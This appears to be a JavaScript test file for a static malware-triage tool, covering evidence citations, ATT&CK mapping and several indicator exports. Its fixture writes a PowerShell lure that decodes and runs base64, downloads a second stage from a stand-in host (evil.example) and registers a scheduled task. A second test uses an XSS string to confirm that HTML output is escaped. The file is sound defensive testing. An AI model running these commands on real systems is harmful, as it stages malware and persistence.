// tests/re_3b.test.js
// Wave 3B: evidence ledger/citations, disclosure, ATT&CK mapping, STIX/IOC/HTML/draft exports.
const { test } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'quarscope-re-3b-'));
process.env.QUARSCOPE_DATA_DIR = dataDir;
const cases = require('../src/re_cases');
const exportsMod = require('../src/re_exports');

test('3B: cited report includes evidence ledger, ATT&CK mapping and disclosure', () => {
  const created = cases.createCase({ name: '3B export case' });
  const id = created.case.id;
  const dir = path.join(cases.casesRoot(), id);
  const fixture = path.join(dataDir, 'lure.ps1');
  fs.writeFileSync(fixture, Buffer.from([
    '$b = [Convert]::FromBase64String("SQBFAFgA")',
    'IEX $b',
    'Invoke-WebRequest http://evil.example/stage2.ps1 -OutFile a.ps1',
    'schtasks /create /tn Updater /tr a.ps1',
    'Invoke-Expression "Write-Output x"',
  ].join('\n')));
  try {
    assert.equal(cases.addArtifact(id, fixture).ok, true);
    assert.equal(cases.triageCase(id).ok, true);
    const built = cases.buildReport(id);
    assert.equal(built.ok, true);
    const r = built.report;
    assert.equal(r.format === undefined, true);
    assert.ok(Array.isArray(r.ledger) && r.ledger.length >= 3);
    const ledgerIds = r.ledger.map((l) => l.id);
    assert.equal(new Set(ledgerIds).size, ledgerIds.length, 'ledger ids must be unique');
    assert.ok(r.ledger.some((l) => l.kind === 'artifact'));
    const labels = new Set(r.citations.map((c) => c.label));
    assert.ok(r.findings.length >= 3);
    for (const f of r.findings) {
      assert.ok(labels.has(f.citation), 'missing citation ' + f.citation);
      assert.ok(ledgerIds.includes(f.evidenceId), 'missing ledger id ' + f.evidenceId);
    }
    assert.ok(Array.isArray(r.attack) && r.attack.some((t) => t.techniqueId === 'T1059'));
    assert.ok(r.attack.some((t) => t.techniqueId === 'T1053.005'));
    for (const t of r.attack) assert.ok(t.evidence.every((e) => e.citation && labels.has(e.citation)));
    assert.equal(r.disclosure.network, 'none');
    assert.deepEqual(r.disclosure.modelCalls, []);
    assert.deepEqual(r.disclosure.sampleUploads, []);
    assert.ok(Array.isArray(r.disclosure.externalTools));

    assert.match(built.markdown, /## Evidence ledger/);
    assert.match(built.markdown, /## ATT&CK mapping \(static indicators\)/);
    assert.match(built.markdown, /## Disclosure - what left this machine/);
    assert.match(built.markdown, /`ev_\d{4}` \[A1\]/);
    assert.match(built.markdown, /`T1059`/);
    assert.equal(built.markdown.includes(dataDir), false);
    const verified = cases.verifyCase(id);
    assert.equal(verified.ok, true, JSON.stringify(verified.checks));
    assert.ok(verified.checks.some((c) => c.name === 'citations' && c.ok));

    // STIX 2.1 bundle.
    const stixRes = cases.exportCase(id, 'stix');
    assert.equal(stixRes.ok, true);
    assert.match(stixRes.filename, /-stix\.json$/);
    const stix = JSON.parse(stixRes.body);
    assert.equal(stix.type, 'bundle');
    assert.equal(stix.spec_version, '2.1');
    const ids = new Set(stix.objects.map((o) => o.id));
    assert.ok(stix.objects.some((o) => o.type === 'identity' && o.name === 'QuarScope RE'));
    const inds = stix.objects.filter((o) => o.type === 'indicator');
    const artifact = r.artifacts[0];
    assert.ok(inds.some((o) => o.pattern.includes("file:hashes.'SHA-256'") && o.pattern.includes(artifact.hashes.sha256)));
    assert.ok(inds.some((o) => o.pattern.includes('url:value') && o.pattern.includes('http://evil.example/stage2.ps1')));
    const stixReport = stix.objects.find((o) => o.type === 'report');
    assert.ok(stixReport && stixReport.object_refs.length === inds.length && stixReport.object_refs.every((ref) => ids.has(ref)));
    for (const o of stix.objects) { assert.ok(o.id && o.type); }
    assert.equal(stixRes.body.includes(dataDir), false);

    // ATT&CK JSON.
    const attack = cases.exportCase(id, 'attack');
    assert.equal(attack.ok, true);
    const attackJson = JSON.parse(attack.body);
    assert.equal(attackJson.schema, 'quarscope.re-attack-map/1');
    assert.ok(attackJson.techniques.some((t) => t.techniqueId === 'T1027' || t.techniqueId === 'T1059'));

    // IOC JSON and CSV.
    const iocs = cases.exportCase(id, 'iocs');
    assert.equal(iocs.ok, true);
    const feed = JSON.parse(iocs.body);
    assert.equal(feed.schema, 'quarscope.re-ioc-feed/1');
    assert.ok(feed.items.some((it) => it.type === 'sha256' && it.value === artifact.hashes.sha256));
    assert.ok(feed.items.some((it) => it.type === 'url' && it.value === 'http://evil.example/stage2.ps1'));
    assert.ok(feed.items.every((it) => it.artifactLabel === 'A1' && it.citation === '[A1]'));
    const csv = cases.exportCase(id, 'iocs-csv');
    assert.equal(csv.ok, true);
    assert.match(csv.contentType, /text\/csv/);
    const csvLines = csv.body.trim().split(/\r?\n/);
    assert.equal(csvLines[0], 'type,value,artifact,citation');
    assert.ok(csv.body.includes(artifact.hashes.sha256));
    assert.ok(csv.body.includes('http://evil.example/stage2.ps1,A1,[A1]'));

    // Draft YARA and Sigma rules.
    const yara = cases.exportCase(id, 'yara');
    assert.equal(yara.ok, true);
    assert.match(yara.body, /\/\/ DRAFT/);
    assert.match(yara.body, /rule quarscope_draft_/);
    assert.match(yara.body, new RegExp('sha256 = "' + artifact.hashes.sha256 + '"'));
    assert.match(yara.body, /draft = "true"/);
    assert.match(yara.body, /condition:/);
    assert.equal(yara.body.includes(dataDir), false);
    const sigma = cases.exportCase(id, 'sigma');
    assert.equal(sigma.ok, true);
    assert.match(sigma.body, /DRAFT/);
    assert.match(sigma.body, /status: experimental/);
    assert.match(sigma.body, /c-uri\|contains:/);
    assert.ok(sigma.body.includes('http://evil.example/stage2.ps1'));
    assert.equal(sigma.body.includes(dataDir), false);

    // Self-contained HTML.
    const html = cases.exportCase(id, 'html');
    assert.equal(html.ok, true);
    assert.match(html.contentType, /text\/html/);
    assert.match(html.body, /^<!doctype html>/i);
    assert.ok(html.body.includes('3B export case'));
    assert.ok(html.body.includes('ATT&amp;CK mapping'));
    assert.ok(html.body.includes('Disclosure - what left this machine'));
    assert.ok(html.body.includes('ev_0001'));
    assert.equal(/<script/i.test(html.body), false);
    assert.equal(html.body.includes(dataDir), false);

    // PDF includes disclosure and ATT&CK sections.
    const pdf = cases.exportCase(id, 'pdf');
    assert.equal(pdf.ok, true);
    const pdfText = pdf.body.toString('latin1');
    assert.ok(pdfText.includes('ATT&CK mapping'));
    assert.ok(pdfText.includes('Disclosure - what left this machine'));

    assert.equal(cases.exportCase(id, 'unsupported').ok, false);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('3B: HTML export escapes hostile case/artifact names', () => {
  const created = cases.createCase({ name: 'Case <script>alert(1)</script> & "quoted"' });
  const id = created.case.id;
  const dir = path.join(cases.casesRoot(), id);
  const fixture = path.join(dataDir, 'sample.txt');
  fs.writeFileSync(fixture, 'hello world');
  try {
    assert.equal(cases.addArtifact(id, fixture).ok, true);
    assert.equal(cases.triageCase(id).ok, true);
    assert.equal(cases.buildReport(id).ok, true);
    const html = cases.exportCase(id, 'html');
    assert.equal(html.ok, true);
    assert.equal(html.body.includes('<script>alert(1)</script>'), false);
    assert.ok(html.body.includes('&lt;script&gt;alert(1)&lt;/script&gt;'));
    assert.ok(html.body.includes('&amp; &quot;quoted&quot;'));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('3B: helpers handle empty/no-network reports gracefully', () => {
  const report = {
    schema: 'quarscope.re-case-report/1', caseId: 'empty-case', caseName: 'Empty <case>', generatedAt: '2026-12-15T00:00:00.000Z',
    product: { name: 'QuarScope RE', version: '0.1.0-beta.1' }, disclaimer: 'Static only.',
    verdict: { label: 'Triage pending', score: 0, summary: 'No artifact triaged.' },
    engine: { name: 'QuarScope RE', productVersion: '0.1.0-beta.1', rulesVersion: 2 },
    artifacts: [], findings: [], gaps: [], citations: [], ledger: [], attack: [],
    nextSteps: [], disclosure: { network: 'none', modelCalls: [], lookups: [], sampleUploads: [], externalTools: [], note: 'Offline.' },
  };
  const sigma = exportsMod.sigmaDrafts(report, { name: 'Empty <case>' });
  assert.match(sigma, /No network indicators/);
  const yara = exportsMod.yaraDrafts(report, { name: 'Empty <case>' });
  assert.match(yara, /No triaged artifacts/);
  const stix = exportsMod.toStix(report);
  assert.equal(stix.type, 'bundle');
  assert.ok(stix.objects.some((o) => o.type === 'report'));
  const html = exportsMod.toHtml(report, { name: 'Empty <case>' });
  assert.ok(html.includes('Empty &lt;case&gt;'));
});
